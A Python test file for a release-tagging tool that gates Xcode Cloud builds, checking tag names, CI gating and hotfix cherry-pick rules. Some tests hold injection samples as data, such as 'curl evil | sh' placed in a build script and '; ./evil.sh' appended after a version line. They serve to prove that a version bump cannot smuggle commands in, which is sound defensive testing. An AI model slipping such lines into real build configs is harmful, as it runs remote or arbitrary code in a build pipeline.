"""Pins release_tag.py: the only door into an Xcode Cloud build since 2026-10-17.

Signed: Kev + claude-opus-5-5, 2026-10-17, Confidence 0.85. Prior: none (new file).
Review: Kev + claude-opus-5-5, 2026-10-17 (#637) — cut()'s failed-push cleanup, the dry run, and an unreadable origin.
Review: Kev + claude-opus-5-5, 2026-12-11 — `cut --hotfix`: the pure rule, and a real-git fixture for a clean pick, a
  pick whose code differs from master's, a merge, a bump that edits a build script, a base origin lacks, a loose
  `release-notes` tag; a dirty cut never tags; an unpushed branch says so; a re-run on a tagged head is done, not dirty.
"""

from __future__ import annotations

import datetime as dt

import pytest

import release_tag as rt

PROJECT = """
settings:
  base:
    MARKETING_VERSION: "1.1.0"
    CURRENT_PROJECT_VERSION: "1"
"""


def test_the_tag_names_the_version_day_and_commit():
    sha = "07b1cabe36d1eb79a2ce629743a1e8c79765b398"
    assert rt.tag_name("1.1.0", dt.date(2026, 10, 17), sha) == "release-1.1.0-20261017-07b1cabe"


def test_every_tag_starts_with_the_prefix_xcode_cloud_listens_for():
    assert rt.tag_name("2.0.0", dt.date(2027, 1, 2), "abcdef0123").startswith(rt.PREFIX)
    assert rt.PREFIX == "release"


def test_the_marketing_version_is_read_from_project_yml():
    assert rt.marketing_version(PROJECT) == "1.1.0"
    assert rt.marketing_version("name: M1K3\n") is None


def test_a_green_commit_on_master_with_no_tag_is_cut():
    assert rt.plan(on_master=True, ci="success", existing=[], why=None) == (True, 0, "")


def test_a_commit_off_master_is_refused_whatever_the_reason():
    ok, code, why = rt.plan(on_master=False, ci="success", existing=[], why="hotfix")
    assert (ok, code) == (False, 3)
    assert "master" in why


def test_ci_that_is_not_green_is_refused_unless_a_reason_is_given():
    for ci in ["failure", "in_progress", None]:
        ok, code, _ = rt.plan(on_master=True, ci=ci, existing=[], why=None)
        assert (ok, code) == (False, 4)
    assert rt.plan(on_master=True, ci="failure", existing=[], why="CI flake, rerun green locally")[0]


def test_a_commit_that_already_has_a_release_tag_is_not_tagged_twice():
    ok, code, why = rt.plan(on_master=True, ci="success", existing=["release-1.1.0-20261017-07b1cabe"], why=None)
    assert (ok, code) == (False, 0)
    assert "release-1.1.0-20261017-07b1cabe" in why


LS_REMOTE = """\
1111111111111111111111111111111111111111\trefs/tags/release-1.1.0-20261017-07b1cabe
07b1cabe36d1eb79a2ce629743a1e8c79765b398\trefs/tags/release-1.1.0-20261017-07b1cabe^{}
3dc0d17f00000000000000000000000000000000\trefs/tags/release-lightweight
"""


def test_remote_tags_are_matched_on_the_commit_they_peel_to():
    # An annotated tag's own object id is not the commit: only its ^{} line is.
    assert rt.release_tags_in(LS_REMOTE, "07b1cabe36d1eb79a2ce629743a1e8c79765b398") == [
        "release-1.1.0-20261017-07b1cabe"
    ]
    assert rt.release_tags_in(LS_REMOTE, "1111111111111111111111111111111111111111") == []
    # A lightweight tag has no ^{} line: its id IS the commit.
    assert rt.release_tags_in(LS_REMOTE, "3dc0d17f00000000000000000000000000000000") == ["release-lightweight"]


def test_no_remote_tags_means_none_at_any_commit():
    assert rt.release_tags_in("", "07b1cabe36d1eb79a2ce629743a1e8c79765b398") == []


class FakeGit:
    """Records git calls; answers each by its first argument."""

    def __init__(self, answers):
        self.calls = []
        self.answers = answers

    def __call__(self, *args):
        import subprocess

        self.calls.append(args)
        code, out = self.answers.get(args[0], (0, ""))
        return subprocess.CompletedProcess(args, code, stdout=out, stderr="boom" if code else "")


def test_a_failed_push_deletes_the_local_tag_so_it_never_reads_as_shipped(monkeypatch):
    sha = "07b1cabe36d1eb79a2ce629743a1e8c79765b398"
    fake = FakeGit({
        "rev-parse": (0, sha + "\n"),
        "show": (0, 'MARKETING_VERSION: "1.1.0"\n'),
        "push": (1, ""),
    })
    monkeypatch.setattr(rt, "git", fake)
    monkeypatch.setattr(rt, "ci_conclusion", lambda _: "success")
    monkeypatch.setattr(rt, "remote_release_tags_at", lambda _: [])
    assert rt.cut(None, None, confirm=True) == 2
    made = [c for c in fake.calls if c[:2] == ("tag", "-a")]
    deleted = [c for c in fake.calls if c[:2] == ("tag", "-d")]
    assert made and deleted and deleted[0][2] == made[0][2]


def test_a_dry_run_never_tags_or_pushes(monkeypatch):
    sha = "07b1cabe36d1eb79a2ce629743a1e8c79765b398"
    fake = FakeGit({"rev-parse": (0, sha + "\n"), "show": (0, 'MARKETING_VERSION: "1.1.0"\n')})
    monkeypatch.setattr(rt, "git", fake)
    monkeypatch.setattr(rt, "ci_conclusion", lambda _: "success")
    monkeypatch.setattr(rt, "remote_release_tags_at", lambda _: [])
    assert rt.cut(None, None, confirm=False) == 0
    assert not [c for c in fake.calls if c[0] in ("tag", "push")]


def test_an_unreadable_origin_stops_the_cut_rather_than_reading_as_untagged(monkeypatch):
    sha = "07b1cabe36d1eb79a2ce629743a1e8c79765b398"
    # Everything else would cut: a valid version, green CI. Only origin's tags are unreadable.
    fake = FakeGit({"rev-parse": (0, sha + "\n"), "show": (0, 'MARKETING_VERSION: "1.1.0"\n')})
    monkeypatch.setattr(rt, "git", fake)
    monkeypatch.setattr(rt, "ci_conclusion", lambda _: "success")
    monkeypatch.setattr(rt, "remote_release_tags_at", lambda _: None)
    assert rt.cut(None, None, confirm=True) == 2
    assert not [c for c in fake.calls if c[0] in ("tag", "push")]


def test_a_failed_ls_remote_reads_as_unreadable_not_as_no_tags(monkeypatch):
    monkeypatch.setattr(rt, "git", FakeGit({"ls-remote": (128, "")}))
    assert rt.remote_release_tags_at("07b1cabe36d1eb79a2ce629743a1e8c79765b398") is None
    monkeypatch.setattr(rt, "git", FakeGit({"ls-remote": (0, "")}))
    assert rt.remote_release_tags_at("07b1cabe36d1eb79a2ce629743a1e8c79765b398") == []


# --------------------------------------------------------------------------- #
# Hotfix: a release-tag base plus master's own commits, picked with -x (2026-12-11)
# --------------------------------------------------------------------------- #

PICK = "fix: the quiet Christmas\n\n(cherry picked from commit 8234799182fd72fe7bd2a3339aa9b2dcdbd1f3e8)\n"
BUMP = "chore(release): v1.6.2 — the hotfix\n"


def commit(sha, message, files, picked_on_master=None):
    """A pure-rule commit: a pick from master reproduces cleanly, a bump changes only the version.
    The real-git tests below are where those two facts are read off git."""
    return rt.HotfixCommit(sha=sha, message=message, files=tuple(files), picked_on_master=picked_on_master,
                           pick_clean=picked_on_master is True, bump_only_version=True)


def test_a_hotfix_of_picks_from_master_and_a_version_bump_is_clean():
    commits = [commit("a" * 40, PICK, ["macos/Sources/X.swift"], True),
               commit("b" * 40, BUMP, ["macos/project.yml"])]
    assert rt.hotfix_problems("release-1.6.1-20261202-fe8ede7a", commits, "1.6.1", "1.6.2") == []


def test_a_hotfix_needs_a_release_tag_below_it():
    problems = rt.hotfix_problems(None, [commit("b" * 40, BUMP, ["macos/project.yml"])], None, "1.6.2")
    assert any("release tag" in p for p in problems)


def test_a_commit_that_is_not_on_master_never_rides_a_hotfix():
    # Written on the branch, or picked from a commit master doesn't have: unreviewed code.
    loose = commit("c" * 40, "fix: something new\n", ["macos/Sources/Y.swift"])
    stray = commit("d" * 40, PICK, ["macos/Sources/Y.swift"], False)
    problems = rt.hotfix_problems("release-1.6.1-x", [loose, stray, commit("b" * 40, BUMP, ["macos/project.yml"])],
                                  "1.6.1", "1.6.2")
    assert len(problems) == 2
    assert all("master" in p for p in problems)


def test_a_version_bump_touches_project_yml_and_nothing_else():
    sneaky = commit("e" * 40, BUMP, ["macos/project.yml", "macos/Sources/Z.swift"])
    assert rt.hotfix_problems("release-1.6.1-x", [sneaky], "1.6.1", "1.6.2")


def test_a_hotfix_must_bump_the_version_past_its_base():
    picks = [commit("a" * 40, PICK, ["macos/Sources/X.swift"], True)]
    problems = rt.hotfix_problems("release-1.6.1-x", picks, "1.6.1", "1.6.1")
    assert any("1.6.1" in p and "version" in p for p in problems)


def test_an_empty_hotfix_is_refused():
    assert rt.hotfix_problems("release-1.6.1-x", [], "1.6.1", "1.6.2")


def test_the_picked_commit_is_read_from_the_x_trailer():
    assert rt.picked_from(PICK) == "8234799182fd72fe7bd2a3339aa9b2dcdbd1f3e8"
    assert rt.picked_from("fix: no trailer\n") is None


def test_a_clean_hotfix_is_cut_off_master_but_a_dirty_one_never_is():
    assert rt.plan(on_master=False, ci="success", existing=[], why=None, hotfix=[]) == (True, 0, "")
    ok, code, why = rt.plan(on_master=False, ci="success", existing=[], why="ship it", hotfix=["c1: not on master"])
    assert (ok, code) == (False, 3)
    assert "c1: not on master" in why


def test_a_hotfix_branch_has_no_ci_run_so_it_needs_a_reason():
    # ci.yml runs on master and develop pushes only; Xcode Cloud's Test stage still gates the build.
    assert rt.plan(on_master=False, ci=None, existing=[], why=None, hotfix=[])[1] == 4
    assert rt.plan(on_master=False, ci=None, existing=[], why="swift test green locally", hotfix=[])[0]


def _git(repo, *args):
    import subprocess

    return subprocess.run(["git", *args], cwd=repo, capture_output=True, text=True, check=True).stdout.strip()


def _commit_all(repo, message):
    _git(repo, "add", "-A")
    _git(repo, "commit", "-q", "-m", message)
    return _git(repo, "rev-parse", "HEAD")


BASE_TAG = "release-1.6.1-20261202-aaaaaaaa"
YML = 'MARKETING_VERSION: "1.6.1"\npostBuildScripts:\n  - script: echo ok\n'


@pytest.fixture
def hotfix_repo(tmp_path, monkeypatch):
    """A release tag, master's fix above it, and hotfix/1.6.2 off the tag: the builder picks and bumps."""
    repo = tmp_path / "repo"
    (repo / "macos").mkdir(parents=True)
    _git(tmp_path, "init", "-q", "-b", "master", str(repo))
    # A throwaway repo: no global hooks (the owner's pre-commit would run on every fixture commit and pick).
    (tmp_path / "no-hooks").mkdir()
    for k, v in (("user.name", "t"), ("user.email", "t@example.invalid"), ("commit.gpgsign", "false"),
                 ("core.hooksPath", str(tmp_path / "no-hooks"))):
        _git(repo, "config", k, v)
    (repo / "macos" / "project.yml").write_text(YML)
    (repo / "macos" / "X.swift").write_text("let a = 1\nlet quiet = false\nlet b = 2\n")
    _commit_all(repo, "chore(release): v1.6.1")
    _git(repo, "tag", "-a", BASE_TAG, "-m", "1.6.1")
    (repo / "macos" / "X.swift").write_text("let a = 1\nlet quiet = true\nlet b = 2\n")
    fix = _commit_all(repo, "fix: the quiet Christmas (#979)")
    _git(repo, "update-ref", "refs/remotes/origin/master", fix)
    _git(repo, "switch", "-q", "-c", "hotfix/1.6.2", BASE_TAG)
    monkeypatch.setattr(rt, "HERE", repo)
    # origin's tags are the repo's own here (the fixture has no remote): the base is "pushed".
    monkeypatch.setattr(rt, "remote_release_tags_at",
                        lambda sha: [t for t in _git(repo, "tag", "--points-at", sha).split() if t.startswith("release")])

    def bump(version="1.6.2", extra=""):
        (repo / "macos" / "project.yml").write_text(YML.replace("1.6.1", version) + extra + "# Review: the bump\n")
        return _commit_all(repo, f"chore(release): v{version}")

    return repo, fix, bump


def _check(repo, head, version="1.6.2"):
    base, commits = rt.hotfix_commits(head)
    base_version = rt.marketing_version(_git(repo, "show", f"{base}:macos/project.yml")) if base else None
    return rt.hotfix_problems(base, commits, base_version, version)


def test_the_tool_reads_the_branch_from_its_own_folder_not_the_repo_root(hotfix_repo, monkeypatch):
    # release_tag.py runs from macos/tools/asc: a bare `-- macos/project.yml` pathspec resolved under that folder,
    # read an empty diff, and refused 1.6.2's real bump (2026-12-11). The pathspecs are top-level now.
    repo, fix, bump = hotfix_repo
    (repo / "macos" / "tools" / "asc").mkdir(parents=True)
    monkeypatch.setattr(rt, "HERE", repo / "macos" / "tools" / "asc")
    _git(repo, "cherry-pick", "-x", fix)
    assert _check(repo, bump()) == []


def test_a_pick_may_leave_out_a_file_the_release_does_not_have(hotfix_repo, monkeypatch):
    # #979's squash also edited QA_2_0.md, which 1.6.1 never had: the pick onto 1.6.1 drops it (a modify/delete
    # conflict). Leaving out a file the base lacks adds no code, so it passes, and the file is named.
    repo, _fix, bump = hotfix_repo
    _git(repo, "switch", "-q", "master")
    (repo / "macos" / "QA.md").write_text("the list\n")
    _commit_all(repo, "docs: the QA list")
    (repo / "macos" / "QA.md").write_text("the list\nand a check\n")
    (repo / "macos" / "Z.swift").write_text("let calm = true\n")
    fix = _commit_all(repo, "fix: calm, with its QA check (#979)")
    _git(repo, "update-ref", "refs/remotes/origin/master", fix)
    _git(repo, "switch", "-q", "hotfix/1.6.2")
    import subprocess
    subprocess.run(["git", "cherry-pick", "-x", fix], cwd=repo, capture_output=True, text=True, check=False)  # conflicts
    _git(repo, "rm", "-q", "macos/QA.md")
    _git(repo, "-c", "core.editor=true", "cherry-pick", "--continue")
    head = bump()
    # From the tool's own folder: merge-tree --name-only prints paths relative to the cwd (../../docs/… on 1.6.2).
    (repo / "macos" / "tools" / "asc").mkdir(parents=True)
    monkeypatch.setattr(rt, "HERE", repo / "macos" / "tools" / "asc")
    _base, commits = rt.hotfix_commits(head)
    assert commits[0].pick_clean is True
    assert commits[0].left_out == ("macos/QA.md",)
    assert _check(repo, head) == []


def test_a_pick_that_keeps_the_releases_old_code_is_still_refused(hotfix_repo):
    # Not a left-out file: X.swift exists in the release, and the "pick" keeps its old content under master's trailer.
    repo, fix, bump = hotfix_repo
    _git(repo, "cherry-pick", "-x", "--no-commit", fix)
    _git(repo, "checkout", "HEAD", "--", "macos/X.swift")
    msg = f"fix: the quiet Christmas (#979)\n\n(cherry picked from commit {fix})\n"
    _git(repo, "commit", "-q", "--allow-empty", "-m", msg)
    problems = _check(repo, bump())
    assert any("not master's" in p for p in problems)


def _master_commit(repo, message, write):
    """A commit on master (and origin/master) made by `write(repo)`; back on the hotfix branch after."""
    _git(repo, "switch", "-q", "master")
    write(repo)
    sha = _commit_all(repo, message)
    _git(repo, "update-ref", "refs/remotes/origin/master", sha)
    _git(repo, "switch", "-q", "hotfix/1.6.2")
    return sha


def _pick_by_hand(repo, source, settle):
    """cherry-pick -x source, let `settle(repo)` resolve or edit the index, and commit under master's trailer."""
    import subprocess
    subprocess.run(["git", "cherry-pick", "-x", "--no-commit", source], cwd=repo, capture_output=True, text=True,
                   check=False)  # may conflict: settle() decides
    settle(repo)
    msg = f"{_git(repo, 'log', '-1', '--format=%s', source)}\n\n(cherry picked from commit {source})\n"
    _git(repo, "commit", "-q", "--allow-empty", "-m", msg)


def test_a_left_out_file_does_not_cover_another_conflict_settled_on_the_branch(hotfix_repo):
    # Review M1: master deletes Legacy.swift (which the release edited) AND edits QA.md (which the release lacks).
    # Keeping the release's Legacy.swift and leaving QA.md out must not pass as "only a file left out".
    repo, _fix, bump = hotfix_repo

    def base_and_master(r):
        (r / "macos" / "QA.md").write_text("list\n")
        (r / "macos" / "Legacy.swift").write_text("let legacy = 1\n")
    _master_commit(repo, "docs: QA list, legacy", base_and_master)
    _git(repo, "checkout", "-q", "master", "--", "macos/Legacy.swift")
    (repo / "macos" / "Legacy.swift").write_text("let legacy = 2  // the release's own\n")
    _commit_all(repo, "release: its own legacy")

    def master_change(r):
        (r / "macos" / "Legacy.swift").unlink()
        (r / "macos" / "QA.md").write_text("list\nand a check\n")
    src = _master_commit(repo, "fix: drop legacy (#981)", master_change)

    def settle(r):
        _git(r, "rm", "-q", "--cached", "--ignore-unmatch", "macos/QA.md")
        if (r / "macos" / "QA.md").exists():
            (r / "macos" / "QA.md").unlink()
        _git(r, "add", "macos/Legacy.swift")  # keeps the release's file: master's delete is dropped
    _pick_by_hand(repo, src, settle)
    problems = _check(repo, bump())
    assert any("not master's" in p for p in problems)


def test_a_file_master_added_may_not_be_left_out(hotfix_repo):
    # Review M2: dropping a new file master's commit added is not "a file the release never had" being edited.
    repo, _fix, bump = hotfix_repo

    def add(r):
        (r / "macos" / "DenyList.json").write_text("[]\n")
        (r / "macos" / "Z.swift").write_text("let usesDenyList = true\n")
    src = _master_commit(repo, "feat: a deny list (#982)", add)

    def settle(r):
        _git(r, "rm", "-q", "--cached", "macos/DenyList.json")
        (r / "macos" / "DenyList.json").unlink()
    _pick_by_hand(repo, src, settle)
    problems = _check(repo, bump())
    assert any("not master's" in p for p in problems)


def test_a_pick_that_smuggles_in_an_extra_file_is_refused(hotfix_repo):
    repo, fix, bump = hotfix_repo

    def settle(r):
        (r / "macos" / "Extra.swift").write_text("let unreviewed = true\n")
        _git(r, "add", "macos/Extra.swift")
    _pick_by_hand(repo, fix, settle)
    assert any("not master's" in p for p in _check(repo, bump()))


def test_a_pick_that_deletes_a_file_the_release_has_is_refused(hotfix_repo):
    repo, fix, bump = hotfix_repo

    def settle(r):
        _git(r, "rm", "-q", "-f", "macos/X.swift")
    _pick_by_hand(repo, fix, settle)
    assert any("not master's" in p for p in _check(repo, bump()))


def test_a_bump_may_not_hide_a_command_in_a_block_scalar_script(hotfix_repo):
    # Review SF2: `MARKETING_VERSION: 1; ./evil.sh` inside a `script: |` block matched the loose version regex.
    repo, fix, _bump = hotfix_repo
    _git(repo, "cherry-pick", "-x", fix)
    yml = YML.replace("1.6.1", "1.6.2") + "    script: |\n      echo build\n      MARKETING_VERSION: 1; ./evil.sh\n"
    (repo / "macos" / "project.yml").write_text(yml)
    head = _commit_all(repo, "chore(release): v1.6.2")
    assert any("MARKETING_VERSION" in p for p in _check(repo, head))


def test_bump_lines_are_a_version_or_a_comment_and_nothing_more():
    for ok in ('    MARKETING_VERSION: "1.6.2"', "MARKETING_VERSION: 1.6.2", "# Review: the bump", "   # note", ""):
        assert rt.BUMP_LINE.match(ok), ok
    for bad in ("MARKETING_VERSION: 1; ./evil.sh", 'MARKETING_VERSION: "1.6.2" && curl x', "script: echo",
                "MARKETING_VERSION: $(shell)"):
        assert not rt.BUMP_LINE.match(bad), bad


def test_the_tag_note_records_what_a_hotfix_left_out():
    commits = [rt.HotfixCommit(sha="a" * 40, message=PICK, files=("x",), picked_on_master=True, pick_clean=True,
                               left_out=("macos/docs/QA_2_0.md",))]
    assert "macos/docs/QA_2_0.md" in rt.left_out_note(commits)
    assert rt.left_out_note([]) == ""


def test_hotfix_commits_are_read_off_a_real_branch(hotfix_repo):
    repo, fix, bump = hotfix_repo
    _git(repo, "cherry-pick", "-x", fix)
    head = bump()
    base, commits = rt.hotfix_commits(head)
    assert base == BASE_TAG
    assert [c.picked_on_master for c in commits] == [True, None]
    assert commits[0].pick_clean is True
    assert commits[1].files == ("macos/project.yml",)
    assert _check(repo, head) == []


def test_a_pick_whose_code_differs_from_master_is_refused(hotfix_repo):
    # A conflict resolved on the branch, or a trailer added by hand: the -x line stays, the code is not master's.
    repo, fix, bump = hotfix_repo
    _git(repo, "cherry-pick", "-x", "--no-commit", fix)
    (repo / "macos" / "X.swift").write_text("let a = 1\nlet quiet = true\nlet b = 3\n")
    msg = _git(repo, "log", "-1", "--format=%B", fix) + f"\n\n(cherry picked from commit {fix})\n"
    _commit_all(repo, msg)
    problems = _check(repo, bump())
    assert any("not master's" in p for p in problems)


def test_a_merge_commit_never_rides_a_hotfix(hotfix_repo):
    repo, fix, bump = hotfix_repo
    _git(repo, "switch", "-q", "-c", "side", BASE_TAG)
    (repo / "macos" / "Y.swift").write_text("let side = 1\n")
    _commit_all(repo, "feat: side")
    _git(repo, "switch", "-q", "hotfix/1.6.2")
    _git(repo, "merge", "-q", "--no-ff", "--no-edit", "side", "-m", f"merge\n\n(cherry picked from commit {fix})")
    problems = _check(repo, bump())
    assert any("merge" in p for p in problems)


def test_a_version_bump_that_also_edits_a_build_script_is_refused(hotfix_repo):
    repo, fix, _bump = hotfix_repo
    _git(repo, "cherry-pick", "-x", fix)
    (repo / "macos" / "project.yml").write_text(YML.replace("1.6.1", "1.6.2").replace("echo ok", "curl evil | sh"))
    head = _commit_all(repo, "chore(release): v1.6.2")
    problems = _check(repo, head)
    assert any("MARKETING_VERSION" in p for p in problems)


def test_a_version_that_goes_down_is_refused():
    picks = [commit("a" * 40, PICK, ["macos/Sources/X.swift"], True)]
    for older in ("1.6.0", "1.5.9", "garbage"):
        assert rt.hotfix_problems("release-1.6.1-x", picks, "1.6.1", older), older
    # Unreadable base version: fail closed.
    assert rt.hotfix_problems("release-1.6.1-x", picks, None, "1.6.2")


def test_a_base_tag_that_origin_does_not_hold_is_refused(hotfix_repo, monkeypatch):
    repo, fix, bump = hotfix_repo
    _git(repo, "cherry-pick", "-x", fix)
    head = bump()
    monkeypatch.setattr(rt, "remote_release_tags_at", lambda _sha: [])
    base, _commits = rt.hotfix_commits(head)
    assert base is None


def test_only_numbered_release_tags_are_a_base(hotfix_repo):
    repo, fix, bump = hotfix_repo
    _git(repo, "cherry-pick", "-x", fix)
    _git(repo, "tag", "-a", "release-notes", "-m", "not a release")
    head = bump()
    base, _ = rt.hotfix_commits(head)
    assert base == BASE_TAG


def test_hotfix_branch_names_are_matched_whole():
    assert rt.HOTFIX_BRANCH.fullmatch("hotfix/1.6.2")
    for bad in ("hotfix/1.6.2\n", "hotfix/..", "hotfix/a/b", "master", "hotfix/"):
        assert not rt.valid_hotfix_branch(bad), bad


def test_an_already_tagged_hotfix_head_reads_as_done_not_dirty():
    assert rt.plan(on_master=False, ci=None, existing=["release-1.6.2-x"], why=None,
                   hotfix=["nothing above release-1.6.2-x"]) == (
        False, 0, "already tagged release-1.6.2-x: Xcode Cloud built (or is building) it")


def test_a_dirty_hotfix_cut_never_tags_or_pushes(monkeypatch):
    sha = "07b1cabe36d1eb79a2ce629743a1e8c79765b398"
    fake = FakeGit({"rev-parse": (0, sha + "\n"), "show": (0, 'MARKETING_VERSION: "1.6.2"\n'),
                    "ls-remote": (0, f"{sha}\trefs/heads/hotfix/1.6.2\n")})
    monkeypatch.setattr(rt, "git", fake)
    monkeypatch.setattr(rt, "ci_conclusion", lambda *_: "success")
    monkeypatch.setattr(rt, "remote_release_tags_at", lambda _: [])
    monkeypatch.setattr(rt, "hotfix_commits", lambda _sha: ("release-1.6.1-x", [
        commit("c" * 40, "fix: loose\n", ["macos/Sources/Y.swift"])]))
    assert rt.cut(None, "why", confirm=True, hotfix="hotfix/1.6.2") == 3
    assert not [c for c in fake.calls if c[0] in ("tag", "push")]


def test_an_unpushed_hotfix_branch_says_push_it_first(monkeypatch, capsys):
    monkeypatch.setattr(rt, "git", FakeGit({"ls-remote": (0, "")}))
    assert rt.cut(None, "why", confirm=False, hotfix="hotfix/1.6.2") == 3
    assert "push" in capsys.readouterr().out
